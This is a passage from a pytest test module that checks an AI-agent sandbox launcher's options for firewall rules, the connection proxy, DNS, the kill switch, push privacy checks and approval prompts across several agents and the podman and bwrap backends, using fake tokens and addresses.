"""Feature matrix: every option family of the launcher, for each agent and backend, checked against what a start
would really do, without a container: the dry-run plan, or a whole start through main() with the backend replaced
by a recorder that keeps the session's config.json, firewall, resolver files, proxy.json and the backend's own
command line.

Each scenario is a small function registered for one feature; the fixture `m` runs it for claude, codex and
opencode on podman and bwrap. Scenarios that only make sense for one agent or backend assert the refusal (and its
message) on the others, so every cell of the matrix checks something concrete. Combinations that interact
(--offline with --allow-*, --no-proxy with --token-proxy, a policy against a project file, --llm with the policy
...) have scenarios of their own.
"""
import importlib.util
import inspect
import json
import os
from pathlib import Path
import re
import stat
import threading
import types

import pytest
import sys

sys.path.insert(0, str(Path(__file__).resolve().parent))
import home_guard  # noqa: E402
import toolchain_fakes as TF  # noqa: E402

home_guard.ensure()  # tests write logins: never into the real HOME, also when conftest.py was not run


ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("sandbox_feature_matrix", ROOT / "sandbox/agent_sandbox.py")
s = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(s)
AGENTS = ("claude", "codex", "opencode")
BACKENDS = ("podman", "bwrap")
COMBOS = [(agent, backend) for agent in AGENTS for backend in BACKENDS]
# Hermes: its own scenarios on both backends (HERMES below).
HERMES_COMBOS = [("hermes", backend) for backend in BACKENDS]
# DeepSeek Harness and Qwen Code: their own scenarios (DSH, QWEN).
DSH_COMBOS = [("dsh", backend) for backend in BACKENDS]
QWEN_COMBOS = [("qwen", backend) for backend in BACKENDS]
# Goose: its own scenarios (GOOSE).
GOOSE_COMBOS = [("goose", backend) for backend in BACKENDS]
# OpenHands: its own scenarios (OPENHANDS).
OPENHANDS_COMBOS = [("openhands", backend) for backend in BACKENDS]
# nanobot: its own scenarios (NANOBOT).
NANOBOT_COMBOS = [("nanobot", backend) for backend in BACKENDS]
# Letta Code: its own scenarios (LETTA).
LETTA_COMBOS = [("letta", backend) for backend in BACKENDS]
# OpenCode 2: its own scenarios (OPENCODE2).
OPENCODE2_COMBOS = [("opencode2", backend) for backend in BACKENDS]
# Pi: its own scenarios (PI).
PI_COMBOS = [("pi", backend) for backend in BACKENDS]
# oh-my-pi: its own scenarios (OMP).
OMP_COMBOS = [("omp", backend) for backend in BACKENDS]
# Mistral Vibe: its own scenarios (VIBE).
VIBE_COMBOS = [("vibe", backend) for backend in BACKENDS]
# The launcher loads its helper modules afresh for every call; once is enough here (they read the environment
# when called, not when loaded), and keeps the matrix fast. (Not the parser: parse_args extends its list defaults.)
def thread_name(target):
    """The name a recorded thread is known by: its function's; the safeguard watch's (Watch.watch) is "safeguards",
    not "watch", which is the approvals' watcher; the usage limits' (limits.py, 0.2.77: a watcher of the LLM answers'
    limit records, asks nothing) is "limits", not "serve"."""
    if getattr(target, "__qualname__", "") == "Watch.watch":
        return "safeguards"
    if getattr(target, "__module__", "") == "sandbox_limits":
        return "limits"
    if getattr(target, "__module__", "").endswith("mcp_pins"):
        return "watch_pins"  # the live pin watch of the MCP servers' first tool lists (mcp_pins.watch): asks nothing
    return getattr(target, "__name__", str(target))


CACHED = {name: getattr(s, f"load_{name}_module")() for name in ("privacy", "kits", "approvals", "login", "sessions")}
GITHUB = s.PRESETS["github"]
VPN_PEER = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg="
VPN_CONFIG = """[Interface]
PrivateKey = {key}
Address = 10.66.1.2/32, fd00:66::2/128
DNS = 10.66.0.1, fd00:66::1
[Peer]
PublicKey = {peer}
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = vpn.example.org:51820
"""
TOKEN = "matrix-fixture-token-0123456789"  # shaped like no real provider's token
HOST_ROUTES = ("192.168.1.0/24", "fd17:625c:f037:2::/64")


def address(host):
    """A stable documentation address per host name (TEST-NET-3)."""
    return f"203.0.113.{sum(host.encode()) % 250 + 1}"


def vpn_address(host):
    """The address of a host name as the VPN's resolver answers (another range than the host's own answer)."""
    return f"198.18.7.{sum(host.encode()) % 250 + 1}"


class Started(Exception):
    """Raised by the recorder when a start that should have been refused reached the backend."""


class Matrix:
    """One agent on one backend, with a private host: HOME, XDG directories, tools, /dev and CDI are fakes."""

    def __init__(self, agent, backend, tmp_path, monkeypatch, capsys):
        self.agent, self.backend, self.tmp = agent, backend, tmp_path
        self.monkeypatch, self.capsys = monkeypatch, capsys
        self.work = tmp_path / "work"
        self.work.mkdir()
        self.threads, self.mcp_started = [], []

    # --- starting --------------------------------------------------------------------------------------

    def argv(self, *options, agent_args=()):
        return [self.agent, "--backend", self.backend, "--workspace", str(self.work), "--no-tmux", *options,
                *(["--", *agent_args] if agent_args else [])]

    def plan(self, *options, agent_args=()):
        """The dry-run plan (JSON) of a start with OPTIONS (and the agent's AGENT_ARGS)."""
        self.capsys.readouterr()
        assert s.launch(self.argv(*options, "--dry-run", agent_args=agent_args)) == 0
        return json.loads(self.capsys.readouterr().out)

    def refused(self, *options, match, agent_args=()):
        """A start with OPTIONS (and the agent's AGENT_ARGS) stops with a ValueError matching MATCH before the
        backend runs."""
        with pytest.raises(ValueError, match=match):
            self.run(*options, agent_args=agent_args)

    def warned(self, *options, match):
        """A dry run of a start with OPTIONS is given (you decide what a sandbox gets) and warns with a text matching
        MATCH (the launcher's warner: standard error and launcher.log). The warnings."""
        said, real = [], s.warner
        s.warner = lambda warn=None: warn or said.append
        try:
            self.plan(*options)
        finally:
            s.warner = real
        assert any(re.search(match, text) for text in said), (options, said)
        return said

    def run(self, *options, agent_args=()):
        """A whole start through main(); the backend is a recorder. Returns what the sandbox would get."""
        seen = types.SimpleNamespace()

        def backend(a, session, home):
            seen.a, seen.home = a, home
            seen.config = json.loads((session / "config.json").read_text())
            seen.run_record = json.loads((a.control_dir / "run.json").read_text())  # what `sandbox-ai net` reads
            # What `sandbox-ai devices` and the device watcher read.
            seen.device_grants = json.loads((a.control_dir / "devices.json").read_text())["grants"] \
                if (a.control_dir / "devices.json").exists() else []
            seen.device_rules = json.loads((a.control_dir / "device-rules.json").read_text())
            seen.env = seen.config["env"]
            seen.files = {p.name: p.read_text() for p in session.iterdir() if p.is_file()}
            # The session's bin/ (first on the agent's PATH): the privacy pre-check, the browser shims.
            seen.bin = sorted(p.name for p in (session / "bin").glob("*"))
            # Hermes' managed configuration (session/hermes, mounted read-only at /etc/hermes).
            seen.hermes = {str(p.relative_to(session / "hermes")): p.read_text()
                           for p in (session / "hermes").rglob("*") if p.is_file()}
            # DSH's patch (session/dsh, at /etc/dsh), Qwen Code's system settings (session/qwen, at /etc/qwen-code),
            # Goose's system configuration (session/goose, at /etc/goose), the settings OpenHands' start applies
            # (session/openhands, at /etc/openhands), sandbox-ai's settings for nanobot
            # (session/nanobot, at /etc/nanobot), Letta Code's start (session/letta, at
            # /etc/letta), sandbox-ai's extension for Pi (session/pi, at /etc/pi), sandbox-ai's settings layer, extension
            # and plugin for oh-my-pi (session/omp, at /etc/omp).
            seen.managed = {agent: {str(p.relative_to(session / agent)): p.read_text()
                                    for p in (session / agent).rglob("*") if p.is_file()}
                            for agent in ("dsh", "qwen", "goose", "openhands", "nanobot", "letta", "opencode2", "pi", "omp", "vibe", "zcode")}
            # --nested-containers: the engines' configuration inside (session/containers).
            seen.containers = {p.name: p.read_text() for p in (session / "containers").glob("*")}
            seen.firewall = seen.files["firewall.nft"]
            proxy_dir = getattr(a, "proxy_dir", None)
            seen.proxy = json.loads((proxy_dir / "proxy.json").read_text()) if proxy_dir else None
            seen.proxy_files = sorted(p.name for p in proxy_dir.iterdir()) if proxy_dir else []
            seen.push = json.loads((proxy_dir / "push.json").read_text()) if "push.json" in seen.proxy_files else None
            seen.home_files = sorted(str(p.relative_to(home)) for p in home.rglob("*") if p.is_file())
            seen.home_text = {str(p.relative_to(home)): p.read_text(errors="replace") for p in home.rglob("*")
                              if p.is_file() and p.stat().st_size < 1 << 20}
            seen.kit_mounts = [(str(src), dest, mode) for src, dest, mode in getattr(a, "kit_mounts", [])]
            # What the read-only kit mounts hold (the staging directory goes with the run).
            seen.kit_entries = {dest: sorted(p.name for p in Path(src).iterdir())
                                for src, dest, _ in getattr(a, "kit_mounts", []) if Path(src).is_dir()}
            auth = home / s.AUTH_TARGETS[self.agent]
            seen.auth = (auth.read_text(), stat.S_IMODE(auth.stat().st_mode)) if auth.exists() else None
            if self.backend == "podman":
                seen.create, seen.command = s.pod_commands(a, "agent-matrix", session, home)
            else:
                a.runtime = []  # the fake agent lies outside the directories --runtime accepts
                seen.command = s.bwrap_command(a, session, home)
                seen.slirp = None if a.offline else s.slirp_command(a, 4242, 9)
            seen.joined = " ".join(map(str, seen.command))
            return 0

        self.monkeypatch.setattr(s, "run_pod" if self.backend == "podman" else "run_bwrap", backend)
        self.monkeypatch.setattr(s, "run_bwrap" if self.backend == "podman" else "run_pod",
                                 lambda *a: (_ for _ in ()).throw(Started("wrong backend")))
        self.capsys.readouterr()
        assert s.main(self.argv(*options, agent_args=agent_args)) == 0
        seen.err = self.capsys.readouterr().err
        return seen

    # --- host fixtures -----------------------------------------------------------------------------------

    def private_file(self, name, text, mode=0o600):
        path = self.tmp / name
        path.write_text(text)
        path.chmod(mode)
        return path

    def project_file(self, document, trust=True):
        document = {"version": 1, "agent": self.agent, **document}
        path = self.work / s.CONFIG_NAME
        path.write_text(json.dumps(document))
        if trust:
            s.trust_config(path)
        return path

    def policy(self, **policy):
        self.monkeypatch.setattr(s, "load_policy", lambda path=None: {"version": 1, **policy})

    def mount(self, src, dest):
        """Bind arguments of the backend's command line for SRC at DEST (podman --mount or bwrap --bind)."""
        return f"src={src},dst={dest}" if self.backend == "podman" else f"{src} {dest}"

    def vpn_profile(self, name="corp", text=None, *tailscale):
        """A VPN profile as `sandbox-ai vpn add` makes it (its keys in the secret files); returns the private key."""
        self.monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")
        key = self.vpn.generate_private_key()
        if text is None and tailscale:
            assert self.vpn.main(["add", name, "--tailscale", *tailscale], out=lambda line: None) == 0
            return None
        source = self.private_file(f"{name}.conf", (text or VPN_CONFIG).format(key=key, peer=VPN_PEER))
        assert self.vpn.main(["add", name, "--wireguard", str(source)], out=lambda line: None) == 0
        return key

    def fake_vpn(self, inside=None, tunnel=None, host=None):
        """The VPN container replaced by a recorder: its podman calls, its command line and standard input, and the
        events it answers with (the tunnel's facts, the checks from inside, the names resolved through it)."""
        record = types.SimpleNamespace(podman=[], containers=[], closed=False)
        vpn = self.vpn
        self.monkeypatch.setattr(vpn, "podman_run", lambda command, **kw: record.podman.append(command)
                                 or types.SimpleNamespace(returncode=0, stdout="", stderr=""))
        facts = {"interface": "wg0", "implementation": "kernel", "ipv4": True, "ipv6": True, "full4": True,
                 "full6": True, "endpoints": ["198.51.100.7:51820"], "dns": ["10.66.0.1", "fd00:66::1"], **(tunnel or {})}
        seen = {"ipv4": {"ip": "185.65.134.10", "vpn": None, "url": "https://api64.ipify.org/?format=json"},
                "ipv6": {"ip": "2a03:1b20::10", "vpn": None, "url": "https://api64.ipify.org/?format=json"},
                "dns": {"servers": facts["dns"], "configured": True, "routes": {d: facts["interface"] for d in facts["dns"]},
                        "answers": {d: True for d in facts["dns"]}, "egress": ["185.65.134.200"]}, **(inside or {})}

        class Tunnel:
            def __init__(self, command, data, say):
                record.containers.append((command, data))
                self.data = data

            def wait_ready(self, timeout=0):
                return {"event": "ready", "tunnel": facts, "checks": seen,
                        "hosts": {name: [vpn_address(name)] for name in self.data["resolve"]}}

            def follow(self, on_event, on_end=None):
                record.follow = on_event

            def close(self):
                record.closed = True
        self.monkeypatch.setattr(vpn, "Tunnel", Tunnel)
        self.monkeypatch.setattr(vpn, "host_baseline", lambda settings: host or {
            "ipv4": "198.18.200.1", "ipv6": "2001:db8:ff::1", "dns_egress": ["198.18.53.53"]})
        return record


@pytest.fixture(params=COMBOS, ids=[f"{agent}-{backend}" for agent, backend in COMBOS])
def m(request, tmp_path, monkeypatch, capsys):
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=HERMES_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in HERMES_COMBOS])
def hm(request, tmp_path, monkeypatch, capsys):
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=DSH_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in DSH_COMBOS])
def dm(request, tmp_path, monkeypatch, capsys):
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=QWEN_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in QWEN_COMBOS])
def qm(request, tmp_path, monkeypatch, capsys):
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=GOOSE_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in GOOSE_COMBOS])
def gm(request, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")  # the gateway's bot token and API keys, kept as files
    monkeypatch.setenv("GOOSE_FAKE_BOT", "123456:not-a-bot-token")
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=OPENHANDS_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in OPENHANDS_COMBOS])
def om(request, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")  # API keys, kept as files
    monkeypatch.setenv("GOOSE_FAKE_BOT", "sk-ant-not-a-key")
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=NANOBOT_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in NANOBOT_COMBOS])
def nm(request, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")  # the Telegram channel's bot token and API keys, kept as files
    monkeypatch.setenv("NANOBOT_FAKE_BOT", "123456:not-a-bot-token")
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=LETTA_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in LETTA_COMBOS])
def lm(request, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")  # API keys, kept as files
    monkeypatch.setenv("GOOSE_FAKE_BOT", "123456:not-a-bot-token")
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=OPENCODE2_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in OPENCODE2_COMBOS])
def om2(request, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")  # API keys, kept as files
    monkeypatch.setenv("GOOSE_FAKE_BOT", "sk-ant-not-a-key")
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=PI_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in PI_COMBOS])
def pm(request, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")  # API keys, kept as files
    monkeypatch.setenv("GOOSE_FAKE_BOT", "123456:not-a-bot-token")
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=OMP_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in OMP_COMBOS])
def omm(request, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")  # API keys, kept as files
    monkeypatch.setenv("GOOSE_FAKE_BOT", "123456:not-a-bot-token")
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


@pytest.fixture(params=VIBE_COMBOS, ids=[f"{agent}-{backend}" for agent, backend in VIBE_COMBOS])
def vbm(request, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")  # API keys, kept as files
    monkeypatch.setenv("GOOSE_FAKE_BOT", "123456:not-a-bot-token")
    return make_matrix(*request.param, tmp_path, monkeypatch, capsys)


def make_matrix(agent, backend, tmp_path, monkeypatch, capsys):
    host = tmp_path / "host"
    host.mkdir()
    runtime = tmp_path / "run"
    runtime.mkdir(mode=0o700)
    monkeypatch.setenv("HOME", str(host))
    monkeypatch.setenv("XDG_RUNTIME_DIR", str(runtime))
    for name in ("XDG_DATA_HOME", "XDG_STATE_HOME", "XDG_CONFIG_HOME", "XDG_CACHE_HOME", "CODEX_HOME",
                 "CLAUDE_CONFIG_DIR", "WAYLAND_DISPLAY", "GIT_CONFIG_GLOBAL"):
        monkeypatch.delenv(name, raising=False)
    tools = tmp_path / "bin"
    tools.mkdir()
    for name in s.AUTH_TARGETS:
        (tools / name).write_text("#!/bin/sh\nexit 0\n")
        (tools / name).chmod(0o700)
    monkeypatch.setattr(s.shutil, "which", lambda name: str(tools / name) if name in s.AUTH_TARGETS
                        else "/usr/bin/" + name)
    monkeypatch.setattr(s.os, "geteuid", lambda: 1000)
    monkeypatch.setattr(s, "has_controlling_terminal", lambda: False)
    monkeypatch.setattr(s, "check_tiocsti", lambda: None)
    # Neither the host's policy nor its logins, DNS or systemd take part.
    monkeypatch.setattr(s, "load_policy", lambda path=None: {})
    monkeypatch.setattr(s, "auth_sources", lambda name: [(host / "no-login.json", s.AUTH_TARGETS[name])])
    monkeypatch.setattr(s, "resolve_hosts", lambda hosts: {h: [address(h)] for h in hosts})
    monkeypatch.setattr(s, "resolve_pod_hosts", lambda a, hosts: {h: [address(h)] for h in hosts})
    monkeypatch.setattr(s, "user_manager_running", lambda: True)
    # The host's routes, for --subnet (the test machine's own stay out).
    monkeypatch.setattr(s, "host_routes", lambda files=None: [s.ipaddress.ip_network(n) for n in HOST_ROUTES])
    monkeypatch.setattr(s, "delegated_controllers", lambda path=None: {"memory", "cpu", "pids"})
    monkeypatch.setattr(s.os, "cpu_count", lambda: 8)
    for name, module in CACHED.items():
        monkeypatch.setattr(s, f"load_{name}_module", lambda module=module: module)
    matrix = Matrix(agent, backend, tmp_path, monkeypatch, capsys)
    # Approval watchers and MCP servers are recorded, not started.
    real_thread = threading.Thread

    def thread(*args, target=None, **kwargs):
        matrix.threads.append(thread_name(target))
        return real_thread(target=lambda *a: None, daemon=True)
    monkeypatch.setattr(s.threading, "Thread", thread)
    mcp = s.load_mcp_module()
    monkeypatch.setattr(mcp, "begin_running", lambda name, a, vpn=None: matrix.mcp_started.append(name) or str)
    monkeypatch.setattr(s, "load_mcp_module", lambda: mcp)
    matrix.vpn = s.load_vpn_module()  # it sees this launcher (with the fakes above) as its own
    monkeypatch.setattr(s, "load_vpn_module", lambda: matrix.vpn)
    return matrix


def scenarios():
    """A registry of scenario functions; `register` is the decorator, the dict maps id -> function."""
    table = {}

    def register(function):
        table[function.__name__.replace("_", "-")] = function
        return function
    return table, register


def provider(m):
    return s.PROVIDERS[m.agent]


# --- network presets and allow options ------------------------------------------------------------------

NETWORK, network = scenarios()


@network
def defaults(m):
    plan = m.plan()
    assert plan["https_hosts"] == provider(m) and plan["nameservers"] == [] and plan["proxy"]["enabled"]
    run = m.run()
    for host in provider(m):
        assert f"{address(host)} {host}" in run.files["hosts"]
        assert f"ip daddr {address(host)} tcp dport 443 accept" in run.firewall
    assert "dport 53" not in run.firewall and "\n  accept\n" not in run.firewall
    assert "redirect to :" in run.firewall  # every TCP connection passes the proxy
    if m.backend == "podman":
        assert run.create[run.create.index("--network") + 1] == s.POD_NETWORK


@network
def killswitch_knows_the_model_api_and_has_its_chain(m):
    """What sandbox-ai net cut needs during the run: the provider's hosts with the addresses the start pinned, the
    host's ports, the cut chain in the firewall, jumped to before anything of the output chain."""
    run = m.run("--allow-pypi")
    killswitch = run.config["killswitch"]
    assert killswitch["api"]["names"] == provider(m) and "pypi.org" not in killswitch["api"]["names"]
    assert killswitch["api"]["https"] == sorted({address(host) for host in provider(m)})
    assert killswitch["api"]["tcp"] == killswitch["api"]["loopback"] == [] and killswitch["host_ports"] == []
    assert killswitch["tor"] is False and killswitch["bypass"] == [] and killswitch["machine_host"] is None
    settings = s.RUNTIME.cut_settings(killswitch)  # as the supervisor takes it
    assert settings["api"]["https"] == killswitch["api"]["https"]
    assert " chain cut {\n }" in run.firewall
    output = run.firewall[run.firewall.index(" chain output {"):]
    assert output.splitlines()[1] == "  jump cut"
    # Without the provider's defaults there is no model API to keep: "api" keeps nothing then.
    assert m.run("--no-provider-defaults").config["killswitch"]["api"]["https"] == []


@network
def offline(m):
    plan = m.plan("--offline")
    assert plan["https_hosts"] == [] and plan["offline"] and not plan["proxy"]["enabled"]
    run = m.run("--offline")
    assert run.proxy is None and run.config["proxy"] is None and not run.config["ask"]
    assert "tcp dport 443 accept" not in run.firewall and "redirect" not in run.firewall
    assert not any(name in run.env for name in s.CA_BUNDLE_VARIABLES)
    if m.backend == "podman":
        assert run.create[run.create.index("--network") + 1] == "none"


@network
def profile_offline_equals_offline(m):
    assert m.plan("--profile", "offline")["https_hosts"] == [] and m.plan("--profile", "offline")["offline"]


@network
def profile_development(m):
    hosts = m.plan("--profile", "development")["https_hosts"]
    assert hosts == list(dict.fromkeys(provider(m) + s.FRONTIER + s.PRESETS["pypi"] + GITHUB))


@network
def profile_frontier_and_flag_agree(m):
    assert m.plan("--profile", "frontier")["https_hosts"] == m.plan("--frontier")["https_hosts"] \
        == list(dict.fromkeys(provider(m) + s.FRONTIER))


@network
def profile_dns(m):
    plan = m.plan("--profile", "dns")
    assert plan["nameservers"] == s.DEFAULT_NAMESERVERS and plan["https_hosts"] == provider(m)
    run = m.run("--profile", "dns")
    assert all(f"ip daddr {ns} udp dport 53 accept" in run.firewall for ns in s.DEFAULT_NAMESERVERS)
    assert run.files["resolv.conf"] == "".join(f"nameserver {ns}\n" for ns in s.DEFAULT_NAMESERVERS)


@network
def nameserver_replaces_defaults(m):
    run = m.run("--dns", "--nameserver", "9.9.9.9")
    assert run.files["resolv.conf"] == "nameserver 9.9.9.9\n"
    assert "ip daddr 9.9.9.9 tcp dport 53 accept" in run.firewall and "1.1.1.1" not in run.firewall


@network
def egress_all(m):
    plan = m.plan("--profile", "egress-all")
    assert plan["egress_all_allow"] and plan["nameservers"] == s.DEFAULT_NAMESERVERS
    run = m.run("--egress-all-allow")
    assert "\n  accept\n" in run.firewall and run.proxy["allow"]["all"] is True


@network
def presets(m):
    for preset in sorted(s.PRESETS):
        option = f"--allow-{preset}"
        assert m.plan(option)["https_hosts"] == list(dict.fromkeys(provider(m) + s.PRESETS[preset])), option


@network
def explicit_only(m):
    plan = m.plan("--no-provider-defaults", "--allow-host", "example.org")
    assert plan["https_hosts"] == ["example.org"]
    run = m.run("--no-provider-defaults", "--allow-host", "example.org")
    assert f"ip daddr {address('example.org')} tcp dport 443 accept" in run.firewall
    assert not any(address(h) in run.firewall for h in provider(m) if address(h) != address("example.org"))


@network
def allow_networks_and_tcp(m):
    run = m.run("--allow", "10.1.2.0/24", "--allow-tcp", "192.0.2.7:5432", "--allow-tcp", "[2001:db8::7]:22")
    assert "ip daddr 10.1.2.0/24 accept" in run.firewall
    assert "ip daddr 192.0.2.7 tcp dport 5432 accept" in run.firewall
    assert "ip6 daddr 2001:db8::7 tcp dport 22 accept" in run.firewall
    assert run.proxy["allow"]["nets"] == ["10.1.2.0/24"]
    assert run.proxy["ssh"]["allowed_tcp"] == [["192.0.2.7", 5432], ["2001:db8::7", 22]]


@network
def host_port_is_podman_only(m):
    if m.backend == "bwrap":
        m.refused("--allow-host-port", "11434", match="--allow-host-port needs the Podman backend")
        return
    run = m.run("--allow-host-port", "11434", "--allow-host-port", "3080")
    network_value = run.create[run.create.index("--network") + 1]
    assert "-T,3080,-T,11434" in network_value and "-T,none" not in network_value
    assert "tcp dport != { 3080, 11434 } return" in run.firewall
    assert "127.0.0.1:3080 in the sandbox reaches port 3080" in run.err


@network
def named_network_and_static_ip(m):
    if m.backend == "bwrap":
        m.refused("--network", "lab", "--ip", "10.89.0.5", match="apply only to Podman")
        return
    run = m.run("--network", "lab", "--ip", "10.89.0.5", "--ip6", "fd00::5")
    assert run.create[run.create.index("--network") + 1] == "lab"
    assert run.create[run.create.index("--ip") + 1] == "10.89.0.5" and "--ip6" in run.create
    m.refused("--network", "lab", "--allow-host-port", "8080", match="--allow-host-port needs the Podman backend")


@network
def static_ip_needs_network(m):
    m.refused("--ip", "10.89.0.5", match="Static IP requires --network")
    m.refused("--network", "host", match="Use a named Podman network, not a special network mode")


@network
def offline_conflicts(m):
    for options in (["--allow-host", "example.org"], ["--allow-github"], ["--allow", "10.0.0.0/8"],
                    ["--allow-tcp", "192.0.2.1:22"], ["--dns"], ["--nameserver", "9.9.9.9"], ["--egress-all-allow"],
                    ["--frontier"], ["--profile", "development"], ["--allow-host-port", "3000"]):
        m.refused("--offline", *options, match="--offline conflicts with network permissions")
    # The profile is --offline too.
    m.refused("--profile", "offline", "--allow-pypi", match="--offline conflicts")


@network
def invalid_values(m):
    m.refused("--allow-host", "exa!mple.org", match="Invalid hostname")
    # several items in one value (commas, spaces): one bad item refuses the option and is named
    m.refused("--allow-host", "pypi.org exa!mple.org", match="exa!mple.org")
    m.refused("--allow-tcp", "192.0.2.1", match="--allow-tcp expects IP:PORT")
    m.refused("--nameserver", "fe80::1%eth0", match="scope ID")


# --- connection proxy -------------------------------------------------------------------------------------

PROXY, proxy = scenarios()


@proxy
def proxy_on_by_default(m):
    run = m.run()
    assert run.proxy["port"] == s.PROXY_PORT and run.proxy["push_check"] and run.proxy["no_inspect"] == []
    assert run.config["proxy"]["log"].startswith("connections-") and "push.json" in run.proxy_files
    assert all(run.env[name] == str(s.CA_DIR / "bundle.pem") for name in s.CA_BUNDLE_VARIABLES)
    assert run.env["NODE_EXTRA_CA_CERTS"] == str(s.CA_DIR / "ca.pem")
    assert str(s.PROXY_DIR) in run.joined
    # The connection log goes to the per-project default outside the workspace.
    assert run.a.log_dir.is_relative_to(Path(os.environ["HOME"]) / ".local/state/sandbox-ai/logs")


@proxy
def no_proxy(m):
    plan = m.plan("--no-proxy")
    assert not plan["proxy"]["enabled"] and plan["proxy"]["log_dir"] is None and plan["log_dir"] is None
    run = m.run("--no-proxy")
    assert run.proxy is None and "redirect" not in run.firewall and str(s.PROXY_DIR) not in run.joined
    assert not run.config["ask"] and "BROWSER" not in run.env and not any(n in run.env for n in s.CA_BUNDLE_VARIABLES)
    # Pushes are then checked by the agent's hooks only.
    assert ("core.hooksPath", s.PRIVACY_HOOKS) in git_config(run.env)


def git_config(env):
    """The GIT_CONFIG_* entries of ENV, in order: [(key, value)]."""
    return [(env[f"GIT_CONFIG_KEY_{i}"], env[f"GIT_CONFIG_VALUE_{i}"]) for i in range(int(env.get("GIT_CONFIG_COUNT", 0)))]


@proxy
def no_inspect(m):
    run = m.run("--no-inspect", "Example.ORG", "--no-inspect", "*.corp.example")
    assert run.proxy["no_inspect"] == ["example.org", "*.corp.example"]
    assert m.plan("--no-inspect", "example.org")["proxy"]["no_inspect"] == ["example.org"]


@proxy
def no_inspect_of_a_public_git_host_needs_privacy_check_off(m):
    m.refused("--no-inspect", "github.com", match="would let pushes to github.com pass unchecked")
    m.refused("--no-inspect", "*.gitlab.com", match="gitlab.com")
    run = m.run("--no-inspect", "github.com", "--privacy-check", "off")
    assert run.proxy["no_inspect"] == ["github.com"] and not run.proxy["push_check"]
    assert "push.json" not in run.proxy_files and not run.proxy["ssh"]["block"]


@proxy
def allow_http_rules(m):
    run = m.run("--allow-host", "api.example.org", "--allow-http", "api.example.org GET,HEAD /repos/**")
    rule = run.proxy["http_rules"][0]
    assert rule["host"] == "api.example.org" and rule["methods"] == ["GET", "HEAD"]
    assert rule["addresses"] == [address("api.example.org")]


@proxy
def proxy_only_options_without_proxy(m):
    for switch in (["--no-proxy"], ["--offline"]):
        m.refused(*switch, "--allow-http", "example.org GET /", match="--allow-http needs the connection proxy")
        m.refused(*switch, "--token-proxy", match="--token-proxy needs the connection proxy")


@proxy
def privacy_check_modes(m):
    for mode, push in (("public", True), ("always", True), ("off", False)):
        run = m.run("--privacy-check", mode)
        assert run.proxy["push_check"] is push and run.proxy["ssh"]["block"] is push
        assert (("core.hooksPath", s.PRIVACY_HOOKS) in git_config(run.env)) is push
        assert ("push.json" in run.proxy_files) is push and (run.push or {}).get("mode") == (mode if push else None)


# --- approvals (--ask) -------------------------------------------------------------------------------------

APPROVALS, approvals = scenarios()
# Threads of every start that ask nothing: the memory watch, the safeguards, the system monitor's sampler
# (monitor.Recorder.loop), the workspaces' start checkpoint (checkpoints.Pending.checkpoint) and the watch of its
# network helper (endcause.EndWatch.watch_end: why the run ended).
ASKS_NOTHING = ("watch_memory", "watch_pins", "safeguards", "loop", "checkpoint", "watch_end", "limits")


@approvals
def ask_on_by_default(m):
    run = m.run()
    assert run.config["ask"] is True and run.config["ask_max_scope"] == "always"
    assert run.env["BROWSER"] == "/sandbox/session/bin/xdg-open" and run.env["PATH"].startswith("/sandbox/session/bin:")
    assert run.bin == sorted([s.PRIVACY_HELPER, *s.BROWSER_SHIMS])
    assert {"watch", "serve_browser"} <= set(m.threads)
    assert str(s.BROWSER_DIR) in run.joined


@approvals
def ask_off(m):
    run = m.run("--ask", "off")
    # No approval watchers; the threads are the canaries' (on by default) and the activity timeline's (the default
    # log directory is used).
    # (the memory watch runs as always: it asks nothing)
    threads = [name for name in m.threads if name not in ASKS_NOTHING]
    assert run.config["ask"] is False and "BROWSER" not in run.env and threads == ["follow", "collect"]
    assert run.proxy is not None  # the proxy still runs; it just refuses instead of asking
    assert str(s.BROWSER_DIR) not in run.joined


@approvals
def no_questions_without_the_proxy(m):
    for options in (["--no-proxy"], ["--offline"]):
        run = m.run(*options)
        assert run.config["ask"] is False and set(m.threads) - set(ASKS_NOTHING) == {"follow"}, options  # the canaries' only


@approvals
def remembered_approvals_join_the_options(m):
    approved = Path(os.environ["HOME"]) / ".config/sandbox-ai/approved.json"
    approved.parent.mkdir(parents=True)
